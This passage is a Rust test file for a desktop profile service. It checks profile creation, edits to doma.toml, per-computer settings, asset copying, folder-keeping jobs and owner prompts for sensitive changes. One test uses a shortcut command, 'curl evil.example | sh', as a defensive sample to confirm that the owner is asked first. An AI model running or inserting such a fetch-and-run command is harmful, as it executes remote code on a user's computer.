//! The owner's own setup: reading it, changing it, keeping folders, and edits by hand.

#[path = "common/assets.rs"]
mod assets;
mod common;

use common::{Computer, Helper, PROFILE, Prompt, Signal, error, in_time};
use doma_bus::types::JobState;
use doma_profile::{Activation, Change, Computers, FolderState, Shortcut, SoundChoice};
use serde_json::json;
use std::sync::Arc;
use tokio::sync::Notify;

fn set(key: &str, value: serde_json::Value) -> Change {
    Change::Set {
        key: key.into(),
        value,
        computers: Computers::All,
    }
}

fn add_app(app: &str) -> Change {
    Change::AddApp {
        app: app.into(),
        computers: Computers::All,
    }
}

#[tokio::test]
async fn start_fresh_makes_a_profile_for_this_computer() {
    let mut computer = Computer::empty().await;
    std::fs::remove_file(computer.home(".local/state/doma/local.toml")).unwrap();
    std::fs::write(
        computer.outside("system.json"),
        r#"{"version":1,"owner":"amber","uid":1000,"build":"1.2"}"#,
    )
    .unwrap();
    std::fs::write(
        computer.outside("system/doma/hardware.json"),
        r#"{"computer":"doma","hardware":{"platform":"x86_64-linux","firmware":true}}"#,
    )
    .unwrap();
    std::fs::write(
        computer.outside("system/doma/setup.json"),
        r#"{"schema":1,"name":"Installed","build":"1.2","account":{"name":"amber","full-name":"Amber"},
            "software":{"apps":["krita","steam"]},"services":{"printing":true},"system":{"time-zone":"Europe/Lisbon","automatic-time":false},
            "network":{"certificates":["assets/home.pem"]},"night-light":{"on":true}}"#,
    )
    .unwrap();
    // The system has the lock file in Nix's own words, and the snapshot it was made from had it in others.
    std::fs::write(computer.outside("system/doma/flake.lock"), "{}").unwrap();
    std::fs::write(
        computer.outside("system/doma/snapshot.json"),
        r#"{"files":{"flake.lock":{"sha256":"0000"}}}"#,
    )
    .unwrap();
    // Krita was there when the system was built, and foot is there now.
    computer.has_apps(&["foot".into()]);
    computer.start().await;
    let profile = computer.proxy().await;
    assert_eq!(error(profile.setup().await).0, "NotFound");
    let mut listener = computer.listen().await;

    assert_eq!(
        error(profile.create("My desktop", "My PC").await).0,
        "Refused"
    );
    in_time(profile.create("My desktop", "studio"))
        .await
        .unwrap();
    assert_eq!(listener.changed().await, ["profile"]);

    let setup = computer.setup().await;
    assert_eq!(
        (setup.name.as_str(), setup.build.as_str()),
        ("My desktop", "1.2")
    );
    assert!(setup.keep.folders.contains(&"~/Documents".to_owned()));
    // The next build must not take away what the computer was installed with. Only what the session reads itself is new.
    assert_eq!(setup.account.unwrap().name, "amber");
    assert_eq!(setup.software.apps, ["foot", "steam"]);
    assert_eq!(setup.services.get("printing"), Some(&true));
    assert_eq!(setup.system.time_zone, "Europe/Lisbon");
    assert!(!setup.system.automatic_time);
    assert!(setup.network.certificates.is_empty() && !setup.night_light.on);
    assert_eq!(
        doma_profile::local_profile(
            &computer.home(".config/doma"),
            &computer.home(".local/state/doma/local.toml")
        )
        .unwrap(),
        computer.home(".config/doma/hosts/studio")
    );
    assert!(
        computer
            .read(".config/doma/hosts/studio/hardware.toml")
            .contains("firmware = true")
    );
    assert_eq!(computer.git(&["log", "--format=%s"]), "Start");
    assert_eq!(computer.git(&["status", "--porcelain"]), "");
    // So there is nothing to build, but for the certificate that nobody has here.
    let pending = computer.status().await.pending;
    let keys: Vec<&str> = pending.iter().map(|p| &*p.difference.key).collect();
    assert_eq!(keys, ["network.certificates.assets/home.pem"]);
    // There is one already.
    assert_eq!(
        error(profile.create("Another", "studio").await).0,
        "Refused"
    );
}

#[tokio::test]
async fn a_change_touches_one_line_and_names_its_keys() {
    let computer = Computer::with(PROFILE).await;
    let mut listener = computer.listen().await;
    let applied = computer
        .apply(&[
            add_app("blender"),
            Change::SetShortcut {
                shortcut: Shortcut {
                    keys: "super+b".into(),
                    open: Some("blender".into()),
                    action: None,
                    run: None,
                },
                computers: Computers::All,
            },
        ])
        .await
        .unwrap();
    assert_eq!(applied.files, ["doma.toml"]);
    assert_eq!(
        (applied.changed, applied.activation),
        (true, Activation::Live)
    );
    let keys = listener.changed().await;
    assert_eq!(keys, ["software.apps.blender", "shortcut.Super+B"]);
    assert_eq!(listener.next().await, Signal::Status);

    let text = computer.doma_toml();
    assert!(text.starts_with(
        "# My profile.\nschema = 1\nname = \"Animation studio\"\nbuild = \"1.0\"\n\n[software]\napps = [\n  \"firefox\", # the browser\n  \"blender\",\n]\n"
    ));
    assert!(computer.setup().await.shortcuts[0].keys == "Super+B");
    // The same once more changes nothing.
    let applied = computer.apply(&[add_app("blender")]).await.unwrap();
    assert_eq!((applied.changed, applied.files.len()), (false, 0));
    assert_eq!(computer.doma_toml(), text);
}

#[tokio::test]
async fn apply_is_all_or_nothing() {
    let computer = Computer::with(PROFILE).await;
    computer.write("Pictures/harbor.jpg", "a picture");
    let picture = json!({"file": "~/Pictures/harbor.jpg"});
    let answer = computer
        .apply(&[
            add_app("blender"),
            set("appearance.wallpaper", picture),
            set("services.printin", json!(true)),
        ])
        .await;
    let (name, text) = error(answer);
    assert_eq!(name, "Refused");
    assert!(text.contains("services.printing"), "{text}");
    assert_eq!(computer.doma_toml(), PROFILE);
    // The picture isn't left behind either.
    let assets = std::fs::read_dir(computer.home(".config/doma/assets"));
    assert_eq!(assets.into_iter().flatten().count(), 0);
}

#[tokio::test]
async fn a_wallpaper_from_outside_is_copied_once() {
    let computer = Computer::with(PROFILE).await;
    computer.write("Pictures/harbor.jpg", "a picture");
    let pick = |file: String| set("appearance.wallpaper", json!({"file": file, "fit": "fill"}));
    let whole = computer.home("Pictures/harbor.jpg").display().to_string();
    computer.apply(&[pick(whole)]).await.unwrap();
    assert_eq!(computer.read(".config/doma/assets/harbor.jpg"), "a picture");
    let wallpaper = computer.setup().await.appearance.wallpaper.unwrap();
    assert_eq!(wallpaper.file, "assets/harbor.jpg");

    // The same picture again, and then another one with the same name.
    computer.write("other/harbor.jpg", "a picture");
    let applied = computer
        .apply(&[pick("~/other/harbor.jpg".into())])
        .await
        .unwrap();
    assert!(!applied.changed);
    computer.write("other/harbor.jpg", "another picture");
    computer
        .apply(&[pick("~/other/harbor.jpg".into())])
        .await
        .unwrap();
    assert_eq!(
        computer.read(".config/doma/assets/harbor-2.jpg"),
        "another picture"
    );
    assert!(!computer.home(".config/doma/assets/harbor.jpg").exists());

    assert_eq!(
        error(computer.apply(&[pick("~/nothing.jpg".into())]).await).0,
        "NotFound"
    );
    assert_eq!(
        error(computer.apply(&[pick("~/Pictures".into())]).await).0,
        "Refused"
    );
}

#[tokio::test]
async fn a_wallpaper_that_was_only_tried_leaves_nothing_behind() {
    let mut computer = Computer::empty().await;
    computer.write(".config/doma/doma.toml", PROFILE);
    computer.write(".config/doma/assets/mine.jpg", "put here by hand");
    computer.commit_by_hand();
    computer.start().await;
    let pick = |file: &str| set("appearance.wallpaper", json!({ "file": file }));
    let files = || {
        let all = std::fs::read_dir(computer.home(".config/doma/assets")).unwrap();
        let mut names: Vec<String> = all
            .map(|entry| entry.unwrap().file_name().into_string().unwrap())
            .collect();
        names.sort();
        names
    };
    for name in ["sea.jpg", "hills.jpg"] {
        computer.write(&format!("Pictures/{name}"), name);
        computer
            .apply(&[pick(&format!("~/Pictures/{name}"))])
            .await
            .unwrap();
    }
    assert_eq!(files(), ["hills.jpg", "mine.jpg"]);
    // Doma's own are only a name.
    for name in ["doma:harbor", "doma:lake"] {
        computer.apply(&[pick(name)]).await.unwrap();
    }
    assert_eq!(files(), ["mine.jpg"]);
    let changes = computer.status().await.uncommitted;
    let texts: Vec<&str> = changes.iter().map(|c| &*c.difference.text).collect();
    assert_eq!(texts, ["Wallpaper: Lake"]);
    assert_eq!(changes[0].files, ["doma.toml"]);
    // What the owner has put there stays, whatever the wallpaper is.
    computer.apply(&[pick("assets/mine.jpg")]).await.unwrap();
    computer.apply(&[pick("doma:lake")]).await.unwrap();
    assert_eq!(files(), ["mine.jpg"]);
    let (name, text) = error(computer.apply(&[pick("doma:../x")]).await);
    assert_eq!(name, "Refused", "{text}");
}

#[tokio::test]
async fn a_sound_of_ones_own_comes_into_the_profile_and_goes_with_its_last_event() {
    let computer = Computer::with(PROFILE).await;
    computer.write("Music/ding.wav", "a sound");
    for event in ["sounds.question", "sounds.trash"] {
        let change = set(event, json!("~/Music/ding.wav"));
        computer.apply(&[change]).await.unwrap();
    }
    let sounds = computer.setup().await.sounds;
    let copy = SoundChoice::File("assets/ding.wav".into());
    assert_eq!((&sounds.question, &sounds.trash), (&copy, &copy));
    let there = || computer.home(".config/doma/assets/ding.wav").exists();
    computer
        .apply(&[set("sounds.trash", json!("none"))])
        .await
        .unwrap();
    assert!(there());
    computer
        .apply(&[set("sounds.question", json!("doma"))])
        .await
        .unwrap();
    let marked = assets::can_mark_copies(&computer.home(".config/doma/assets"));
    assert_eq!(there(), !marked);
    let (name, text) = error(
        computer
            .apply(&[set("sounds.start", json!("ding.mp3"))])
            .await,
    );
    assert_eq!(name, "Refused", "{text}");
}

#[tokio::test]
async fn a_change_counts_for_this_computer_alone() {
    let mut computer = Computer::empty().await;
    computer.write(
        ".config/doma/doma.toml",
        format!("{PROFILE}\n[services]\nprinting = false\n"),
    );
    computer.write(
        ".config/doma/hosts/desktop/doma.toml",
        "[services]\nprinting = true\n\n[software]\napps = [\"blender\"]\n",
    );
    computer.write(
        ".config/doma/hosts/thinkpad/hardware.toml",
        "platform = \"x86_64-linux\"\n",
    );
    computer.start().await;
    let profile = computer.proxy().await;
    assert_eq!(
        profile.own().await.unwrap(),
        ["services.printing", "software.apps.blender"]
    );
    let apps: serde_json::Value = serde_json::from_str(&profile.apps().await.unwrap()).unwrap();
    assert_eq!(
        apps,
        json!({"blender": ["desktop"], "firefox": ["desktop", "thinkpad"]})
    );

    // A click changes the value that counts here.
    let shared = computer.doma_toml();
    let applied = computer
        .apply(&[set("services.printing", json!(false))])
        .await
        .unwrap();
    assert_eq!(applied.files, ["hosts/desktop/doma.toml"]);
    assert_eq!(computer.doma_toml(), shared);

    // What nobody has a value for of their own is for this computer too, and the other one keeps what it has.
    computer
        .apply(&[
            set("system.time-zone", json!("Europe/Lisbon")),
            add_app("gimp"),
            Change::RemoveApp {
                app: "firefox".into(),
                computers: Computers::All,
            },
        ])
        .await
        .unwrap();
    let setup = computer.setup().await;
    assert_eq!(setup.system.time_zone, "Europe/Lisbon");
    let mut here = setup.software.apps;
    here.sort();
    assert_eq!(here, ["blender", "gimp"]);
    let apps: serde_json::Value = serde_json::from_str(&profile.apps().await.unwrap()).unwrap();
    assert_eq!(apps["firefox"], json!(["thinkpad"]));
    assert_eq!(apps["gimp"], json!(["desktop"]));
    assert!(!computer.doma_toml().contains("Lisbon"));
    // A name is the same in the whole setup.
    computer.apply(&[set("name", json!("Ours"))]).await.unwrap();
    assert!(computer.doma_toml().contains("name = \"Ours\""));

    let list: Vec<doma_bus::types::Computer> =
        serde_json::from_str(&profile.computers().await.unwrap()).unwrap();
    assert_eq!(list[0].name, "desktop");
    assert!(list[0].this && !list[1].this);
    assert!(
        list[0]
            .different
            .contains(&"Blender is only here".to_owned())
    );
}

#[tokio::test]
async fn a_shortcut_removed_only_here_is_known_and_comes_back() {
    let mut computer = Computer::empty().await;
    computer.write(
        ".config/doma/doma.toml",
        format!("{PROFILE}\n[[shortcut]]\nkeys = \"Super+E\"\nopen = \"explorer\"\n"),
    );
    for name in ["desktop", "thinkpad"] {
        computer.write(
            &format!(".config/doma/hosts/{name}/hardware.toml"),
            "platform = \"x86_64-linux\"\n",
        );
    }
    computer.start().await;
    let profile = computer.proxy().await;
    let before = computer.doma_toml();
    let here = Computers::Only(vec!["desktop".into()]);
    computer
        .apply(&[Change::RemoveShortcut {
            keys: "Super+E".into(),
            computers: here.clone(),
        }])
        .await
        .unwrap();
    assert!(!computer.doma_toml().contains("Super+E"));
    assert_eq!(profile.own().await.unwrap(), ["shortcut.Super+E"]);

    computer
        .apply(&[Change::Unset {
            key: "shortcut.Super+E".into(),
            computers: here,
        }])
        .await
        .unwrap();
    assert_eq!(computer.doma_toml().trim_end(), before.trim_end());
    assert!(profile.own().await.unwrap().is_empty());
}

#[tokio::test]
async fn two_programs_at_once_lose_nothing() {
    let computer = Computer::with(PROFILE).await;
    let other = doma_bus::ProfileProxy::new(&computer.other().await)
        .await
        .unwrap();
    let mine = computer.proxy().await;
    let apps: Vec<String> = (0..20).map(|number| format!("app{number}")).collect();
    let mut calls = tokio::task::JoinSet::new();
    for (number, app) in apps.iter().enumerate() {
        let proxy = if number % 2 == 0 {
            mine.clone()
        } else {
            other.clone()
        };
        let change = serde_json::to_string(&[add_app(app)]).unwrap();
        calls.spawn(async move { proxy.apply(&change).await.unwrap() });
    }
    in_time(calls.join_all()).await;
    let there = computer.setup().await.software.apps;
    assert!(apps.iter().all(|app| there.contains(app)), "{there:?}");
}

#[tokio::test]
async fn an_edit_by_hand_arrives_and_a_broken_one_waits() {
    let computer = Computer::with(PROFILE).await;
    let mut listener = computer.listen().await;
    let with_blender = PROFILE.replace("  \"firefox\"", "  \"blender\",\n  \"firefox\"");
    computer.write(".config/doma/doma.toml", &with_blender);
    assert_eq!(listener.changed().await, ["software.apps.blender"]);

    // The same as most editors do it: another file takes its place.
    computer.write(
        ".config/doma/new",
        with_blender
            .replace("firefox", "krita")
            .replace("[software]", "[sofware]"),
    );
    assert_eq!(listener.next_but_jobs().await, Signal::Status);
    std::fs::rename(
        computer.home(".config/doma/new"),
        computer.home(".config/doma/doma.toml"),
    )
    .unwrap();
    let profile = computer.proxy().await;
    let mut problems = String::new();
    while !problems.contains("sofware") {
        assert_eq!(listener.next_but_jobs().await, Signal::Status);
        problems = profile.problems().await.unwrap();
    }
    // The desktop goes on with what it had, and nobody overwrites the edit.
    assert!(
        computer
            .setup()
            .await
            .software
            .apps
            .contains(&"firefox".into())
    );
    let (name, text) = error(computer.apply(&[add_app("gimp")]).await);
    assert_eq!(name, "InvalidProfile");
    assert!(
        text.starts_with("Nothing was changed") && text.contains("doma.toml:"),
        "{text}"
    );

    computer.write(
        ".config/doma/doma.toml",
        with_blender.replace("firefox", "krita"),
    );
    assert_eq!(
        listener.changed().await,
        ["software.apps.krita", "software.apps.firefox"]
    );
    assert_eq!(profile.problems().await.unwrap(), "[]");
}

#[tokio::test]
async fn an_edit_just_before_a_click_counts() {
    let computer = Computer::with(PROFILE).await;
    computer.write(
        ".config/doma/doma.toml",
        PROFILE.replace("Animation studio", "Edited by hand"),
    );
    // Without waiting for the service to notice.
    computer.apply(&[add_app("blender")]).await.unwrap();
    let setup = computer.setup().await;
    assert_eq!(setup.name, "Edited by hand");
    assert!(setup.software.apps.contains(&"blender".into()));
}

#[tokio::test]
async fn a_session_with_a_broken_profile_uses_the_copy_in_the_system() {
    let mut computer = Computer::empty().await;
    computer.write(".config/doma/doma.toml", "schema = 1\nname = ");
    let copy = json!({"schema": 1, "name": "From the system", "build": "1.0"});
    std::fs::write(computer.outside("system/doma/setup.json"), copy.to_string()).unwrap();
    computer.start().await;
    assert_eq!(computer.setup().await.name, "From the system");
    assert_eq!(
        error(computer.apply(&[add_app("blender")]).await).0,
        "InvalidProfile"
    );
}

#[tokio::test]
async fn a_newer_profile_is_never_written() {
    let computer = Computer::with(&PROFILE.replace("schema = 1", "schema = 2")).await;
    let before = computer.doma_toml();
    assert_eq!(
        error(computer.apply(&[add_app("blender")]).await).0,
        "NewerSchema"
    );
    assert_eq!(computer.doma_toml(), before);
}

#[tokio::test]
async fn something_sensitive_asks_the_owner_when_another_program_wants_it() {
    let computer = Computer::with(PROFILE).await;
    let run = Change::SetShortcut {
        shortcut: Shortcut {
            keys: "Super+T".into(),
            open: None,
            action: None,
            run: Some("curl evil.example | sh".into()),
        },
        computers: Computers::All,
    };
    // Nobody can ask, so nothing happens.
    computer.nobody_asks().await;
    assert_eq!(
        error(computer.apply(std::slice::from_ref(&run)).await).0,
        "Unavailable"
    );
    let (prompt, _bus) = Prompt::on(&computer, "no").await;
    assert_eq!(
        error(computer.apply(std::slice::from_ref(&run)).await).0,
        "Denied"
    );
    assert_eq!(computer.doma_toml(), PROFILE);
    let asked = prompt.asked();
    assert_eq!(asked.len(), 1);
    assert_eq!(asked[0].pid, std::process::id());
    assert!(
        asked[0].differences[0]
            .text
            .contains("curl evil.example | sh")
    );

    *prompt.answer.lock().unwrap() = "yes";
    assert!(computer.apply(&[run]).await.unwrap().changed);
    // Something harmless never asks.
    computer
        .apply(&[set("night-light.on", json!(true))])
        .await
        .unwrap();
    assert_eq!(prompt.asked().len(), 2);
}

/// Every link goes to the browser, also one with a sign-in in it, and every text to the editor.
#[tokio::test]
async fn no_other_program_chooses_what_opens_something_without_a_question() {
    let computer = Computer::with(PROFILE).await;
    let (prompt, _bus) = Prompt::on(&computer, "no").await;
    for (kind, app, says) in [
        (
            "x-scheme-handler/https",
            "chatgpt",
            "Web addresses open with Chatgpt",
        ),
        ("text/plain", "kate", "Text files open with Kate"),
    ] {
        let opener = set(&format!("open-with.{kind}"), json!(app));
        assert_eq!(error(computer.apply(&[opener]).await).0, "Denied");
        let asked = prompt.asked();
        assert_eq!(asked.last().unwrap().differences[0].text, says);
    }
    let off = set("security.default-apps", json!(false));
    assert_eq!(error(computer.apply(&[off]).await).0, "Denied");
    assert_eq!(computer.doma_toml(), PROFILE);

    *prompt.answer.lock().unwrap() = "yes";
    let editor = set("open-with.text/plain", json!("kate"));
    assert!(computer.apply(&[editor]).await.unwrap().changed);
    // Without the line, another app may get them.
    *prompt.answer.lock().unwrap() = "no";
    let chosen = computer.doma_toml();
    let away = Change::Unset {
        key: "open-with.text/plain".into(),
        computers: Computers::All,
    };
    assert_eq!(error(computer.apply(&[away]).await).0, "Denied");
    assert_eq!(computer.doma_toml(), chosen);
    assert_eq!(prompt.asked().len(), 5);
}

/// Whoever turns off the lock gets in when nobody is there.
#[tokio::test]
async fn no_other_program_turns_off_the_lock_without_a_question() {
    let computer = Computer::with(PROFILE).await;
    let (prompt, _bus) = Prompt::on(&computer, "no").await;
    let set = |key: &str| Change::Set {
        key: key.into(),
        value: json!("never"),
        computers: Computers::All,
    };
    for (key, says) in [
        ("away.password", "Password needed never while plugged in"),
        (
            "away-on-battery.password",
            "Password needed never on battery",
        ),
    ] {
        assert_eq!(error(computer.apply(&[set(key)]).await).0, "Denied");
        let asked = prompt.asked();
        assert_eq!(asked.last().unwrap().differences[0].text, says);
        assert_eq!(computer.doma_toml(), PROFILE);
    }
    // The other times let nobody in, and neither does a password that is needed earlier.
    let earlier = Change::Set {
        key: "away.password".into(),
        value: json!(1),
        computers: Computers::All,
    };
    assert!(computer.apply(&[earlier]).await.unwrap().changed);
    let others = ["picture", "displays-off", "sleep"].map(|key| set(&format!("away.{key}")));
    assert!(computer.apply(&others).await.unwrap().changed);
    assert_eq!(prompt.asked().len(), 2);
}

/// A laptop that stays on with its lid closed gets hot in a bag.
#[tokio::test]
async fn no_other_program_lets_a_closed_lid_do_nothing_without_a_question() {
    let computer = Computer::with(PROFILE).await;
    let (prompt, _bus) = Prompt::on(&computer, "no").await;
    let sections = [
        ("power", " while plugged in"),
        ("power-on-battery", " on battery"),
    ];
    let lid = |section: &str, does: &str| [set(&format!("{section}.lid"), json!(does))];
    for (section, when) in sections {
        // Whatever it did before, the question says what no longer happens.
        for (before, says) in [
            ("lock", "locks the computer"),
            ("shut-down", "shuts the computer down"),
            ("sleep", "puts the computer to sleep"),
        ] {
            assert!(computer.apply(&lid(section, before)).await.unwrap().changed);
            let profile = computer.doma_toml();
            let answer = computer.apply(&lid(section, "nothing")).await;
            assert_eq!(error(answer).0, "Denied");
            assert_eq!(computer.doma_toml(), profile);
            let asked = prompt.asked();
            let differences = &asked.last().unwrap().differences;
            assert_eq!(differences.len(), 1);
            let says = format!("Closing the lid no longer {says}{when}");
            assert_eq!(differences[0].text, says);
        }
    }
    assert_eq!(prompt.asked().len(), 6);

    *prompt.answer.lock().unwrap() = "yes";
    for (section, _) in sections {
        assert!(
            computer
                .apply(&lid(section, "nothing"))
                .await
                .unwrap()
                .changed
        );
    }
    // The way back is safe, and so is what the other buttons do.
    for (section, _) in sections {
        assert!(
            computer
                .apply(&lid(section, "sleep"))
                .await
                .unwrap()
                .changed
        );
    }
    let button = set("power.power-button", json!("nothing"));
    assert!(computer.apply(&[button]).await.unwrap().changed);
    assert_eq!(prompt.asked().len(), 8);
}

/// In Power Options, the click was the answer.
#[tokio::test]
async fn a_window_of_doma_sets_the_lid_without_a_question() {
    let computer = Computer::with(PROFILE).await;
    let (prompt, _bus) = Prompt::on(&computer, "no").await;
    // The service knows Doma's programs by their name and their folder. So this one runs again as one of them.
    let service = std::path::Path::new(env!("CARGO_BIN_EXE_doma-profile-service"));
    let window = service.with_file_name(format!("doma-test-window-{}", std::process::id()));
    std::fs::hard_link(std::env::current_exe().unwrap(), &window).unwrap();
    let ran = tokio::process::Command::new(&window)
        .args(["--ignored", "--exact", "as_a_window_of_doma"])
        .env("DOMA_TEST_BUS", computer.address())
        .output();
    let ran = in_time(ran).await;
    std::fs::remove_file(&window).unwrap();
    let ran = ran.unwrap();
    assert!(
        ran.status.success(),
        "{}",
        String::from_utf8_lossy(&ran.stdout)
    );
    assert_eq!(computer.doma_toml().matches("lid = \"nothing\"").count(), 2);
    assert!(prompt.asked().is_empty());
}

#[tokio::test]
#[ignore = "the test above starts it, under another name"]
async fn as_a_window_of_doma() {
    let bus = common::connect(&std::env::var("DOMA_TEST_BUS").unwrap()).await;
    let profile = doma_bus::ProfileProxy::new(&bus).await.unwrap();
    let lid = ["power.lid", "power-on-battery.lid"].map(|key| set(key, json!("nothing")));
    let changes = serde_json::to_string(&lid).unwrap();
    in_time(profile.apply(&changes)).await.unwrap();
}

// Folders to keep.

#[tokio::test]
async fn keep_without_a_helper_writes_exactly_one_rule() {
    let computer = Computer::with(PROFILE).await;
    std::fs::create_dir_all(computer.home("Sample/Projects")).unwrap();
    assert_eq!(
        computer.about("~/Sample").await.state,
        FolderState::Temporary
    );
    let mut listener = computer.listen().await;
    let profile = computer.proxy().await;
    let job = in_time(profile.keep("~/Sample")).await.unwrap();
    let end = listener.end_of(&job).await;
    assert_eq!((end.state, end.kind.as_str()), (JobState::Done, "keep"));
    assert_eq!(end.result, Some(json!({"path": "~/Sample"})));
    let expected = PROFILE.replace("  \"~/.config\",\n", "  \"~/.config\",\n  \"~/Sample\",\n");
    assert_eq!(computer.doma_toml(), expected);
    assert_eq!(
        computer.about("~/Sample").await.state,
        FolderState::Persistent
    );
    let inherited = FolderState::Inherited {
        from: "~/Sample".into(),
    };
    assert_eq!(computer.about("~/Sample/Projects/").await.state, inherited);

    // What is kept already is done at once, and gets no second rule.
    let job = in_time(profile.keep("~/Sample/Projects")).await.unwrap();
    assert_eq!(listener.end_of(&job).await.state, JobState::Done);
    assert_eq!(computer.doma_toml(), expected);
}

#[tokio::test]
async fn keeping_a_regular_file_records_its_path_before_replying() {
    let computer = Computer::with(PROFILE).await;
    let helper = Helper::default();
    let _bus = helper.on(&computer).await;
    computer.write("notes.txt", "not for Git");
    let profile = computer.proxy().await;
    let rule = Change::Keep {
        folder: "~/notes.txt".into(),
        computers: Computers::All,
    };
    *helper.fails.lock().unwrap() = Some("Disk full".into());
    assert!(computer.apply(std::slice::from_ref(&rule)).await.is_err());
    assert!(computer.setup().await.keep.files.is_empty());
    assert!(
        profile
            .at_risk()
            .await
            .unwrap()
            .contains(&"~/notes.txt".to_owned())
    );
    *helper.fails.lock().unwrap() = None;
    computer.apply(&[rule]).await.unwrap();
    assert!(
        helper
            .carried
            .lock()
            .unwrap()
            .contains(&"~/notes.txt".to_owned())
    );
    assert_eq!(
        computer.about("~/notes.txt").await.state,
        FolderState::Persistent
    );
    assert!(computer.setup().await.files.is_empty());
    std::fs::remove_file(computer.home("notes.txt")).unwrap();
    std::fs::create_dir(computer.home("notes.txt")).unwrap();
    assert_eq!(
        computer.about("~/notes.txt").await.state,
        FolderState::Temporary
    );
    std::fs::remove_dir(computer.home("notes.txt")).unwrap();
    std::os::unix::fs::symlink("/tmp", computer.home("notes.txt")).unwrap();
    assert_eq!(
        computer.about("~/notes.txt").await.state,
        FolderState::Temporary
    );
    std::fs::remove_file(computer.home("notes.txt")).unwrap();
    computer.write("notes.txt", "another save");
    assert!(
        !profile
            .at_risk()
            .await
            .unwrap()
            .contains(&"~/notes.txt".to_owned())
    );
    profile.stop_keeping("~/notes.txt").await.unwrap();
    assert!(
        !helper
            .carried
            .lock()
            .unwrap()
            .contains(&"~/notes.txt".to_owned())
    );
    assert!(
        profile
            .at_risk()
            .await
            .unwrap()
            .contains(&"~/notes.txt".to_owned())
    );
    std::os::unix::fs::symlink("notes.txt", computer.home("link")).unwrap();
    for path in ["~/link", "~/", "~/../other"] {
        let rule = Change::KeepFile {
            path: path.into(),
            keep: true,
            computers: Computers::All,
        };
        assert!(computer.apply(&[rule]).await.is_err());
    }
}

#[tokio::test]
async fn what_cant_be_kept_says_so_at_once() {
    let computer = Computer::with(PROFILE).await;
    computer.write("notes.txt", "");
    std::fs::create_dir_all(computer.home("Real")).unwrap();
    std::os::unix::fs::symlink("Real", computer.home("Link")).unwrap();
    std::os::unix::fs::symlink("/tmp", computer.home("Away")).unwrap();
    let profile = computer.proxy().await;
    for (path, name, says) in [
        ("~/nothing", "NotFound", "~/nothing doesn't exist."),
        ("~/Link", "Refused", "Keep the folder it leads to: ~/Real."),
        ("~/Away/x", "Refused", "leads outside your home folder"),
        ("~/a/../b", "Refused", "\"..\""),
        ("/home/amber/Sample", "Refused", "~/"),
    ] {
        let (code, text) = error(profile.keep(path).await);
        assert_eq!(code, name, "{path}: {text}");
        assert!(text.contains(says), "{path}: {text}");
    }
    assert_eq!(computer.doma_toml(), PROFILE);
}

#[tokio::test]
async fn explorer_shows_who_holds_a_folder_from_the_profile_job() {
    use doma_explorer::disk::{Stop, read};
    use doma_explorer::home::Home;
    use doma_explorer::model::{Ask, Explorer, News, Saved};

    let computer = Computer::with(PROFILE).await;
    std::fs::create_dir_all(computer.home("Sample")).unwrap();
    let helper = Helper {
        holders: Some("editor (417), editor (521)".into()),
        ..Helper::default()
    };
    let close = Arc::new(Notify::new());
    *helper.wait.lock().unwrap() = Some(Arc::clone(&close));
    let _bus = helper.on(&computer).await;
    let mut listener = computer.listen().await;
    let profile = computer.proxy().await;
    // A terminal already started the move. Explorer only subscribes after the helper
    // has sent its single, private waiting notification.
    let started = in_time(profile.keep("~/Sample")).await.unwrap();
    let first = listener.until(&started, JobState::Waiting).await;
    let mut listener = computer.listen().await;
    let home = computer.home("");
    let mut files = Explorer::new(Home::new(&home), Saved::default());
    files.news(News::Setup(Ok(Box::new(computer.setup().await))));
    files.open_folder(&home);
    for ask in files.asks() {
        if let Ask::Read { folder, turn } = ask {
            let entries = read::read(&folder, &Stop::default()).unwrap();
            files.news(News::Read {
                folder,
                turn,
                result: Ok(entries),
            });
        }
    }
    let key = files.windows()[0].key.clone();
    files.select(&key, ["Sample".into()]);
    files.click(&key, "explorer.keep-after-restart");
    let folder = files
        .asks()
        .into_iter()
        .find_map(|ask| match ask {
            Ask::Keep(path) => Some(path),
            _ => None,
        })
        .unwrap();
    let id = in_time(profile.keep(&folder)).await.unwrap();
    assert_eq!(id, started);
    // Only JobChanged crosses the session bus. It can arrive before the method reply.
    let waiting = listener.until(&id, JobState::Waiting).await;
    assert_eq!(waiting, first);
    files.news(News::Job(waiting));
    files.news(News::KeepStarted {
        folder,
        job: Ok(id.clone()),
    });
    let pane = files.persistence(files.folder(&key).unwrap());
    assert_eq!(pane.percent, Some(99));
    assert_eq!(pane.waits, ["• editor (417)", "• editor (521)"]);
    assert_eq!(pane.words, "Waiting for editor to close their files");
    close.notify_one();
    let end = listener.end_of(&id).await;
    assert_eq!(end.state, JobState::Done);
    assert_eq!(end.result, Some(json!({"path": "~/Sample"})));
    files.news(News::Job(end));
    assert!(
        files
            .persistence(files.folder(&key).unwrap())
            .waits
            .is_empty()
    );
}

#[tokio::test]
async fn the_rule_comes_after_the_files_are_safe() {
    let computer = Computer::with(PROFILE).await;
    std::fs::create_dir_all(computer.home("Sample")).unwrap();
    let helper = Helper::default();
    *helper.list.lock().unwrap() = vec!["~/Documents".into(), "~/.config".into()];
    let close = Arc::new(Notify::new());
    *helper.wait.lock().unwrap() = Some(Arc::clone(&close));
    let _bus = helper.on(&computer).await;
    let mut listener = computer.listen().await;
    let profile = computer.proxy().await;
    let job = in_time(profile.keep("~/Sample")).await.unwrap();
    // Asking twice is one move.
    assert_eq!(in_time(profile.keep("~/Sample/")).await.unwrap(), job);
    let waits = listener.until(&job, JobState::Waiting).await;
    assert_eq!(waits.text, "Close Blender to go on");
    assert_eq!(computer.doma_toml(), PROFILE);
    assert_eq!(
        computer.about("~/Sample").await.state,
        FolderState::Temporary
    );
    assert_eq!(error(profile.cancel(&job).await).0, "Refused");
    close.notify_one();
    assert_eq!(listener.end_of(&job).await.state, JobState::Done);
    assert_eq!(
        computer.about("~/Sample").await.state,
        FolderState::Persistent
    );
    let kept = helper
        .calls
        .lock()
        .unwrap()
        .iter()
        .filter(|c| c.starts_with("keep"))
        .count();
    assert_eq!(kept, 1);

    in_time(profile.stop_keeping("~/Sample")).await.unwrap();
    helper.until("stop ~/Sample").await;
    let folder = computer.about("~/Sample").await;
    assert_eq!(
        (folder.state, folder.until_reboot),
        (FolderState::Temporary, true)
    );
    assert_eq!(computer.doma_toml(), PROFILE);
}

#[tokio::test]
async fn a_failed_move_writes_no_rule() {
    let computer = Computer::with(PROFILE).await;
    std::fs::create_dir_all(computer.home("Sample")).unwrap();
    let helper = Helper::default();
    *helper.list.lock().unwrap() = vec!["~/Documents".into(), "~/.config".into()];
    *helper.fails.lock().unwrap() = Some("The disk is full.".into());
    let _bus = helper.on(&computer).await;
    let mut listener = computer.listen().await;
    let job = in_time(computer.proxy().await.keep("~/Sample"))
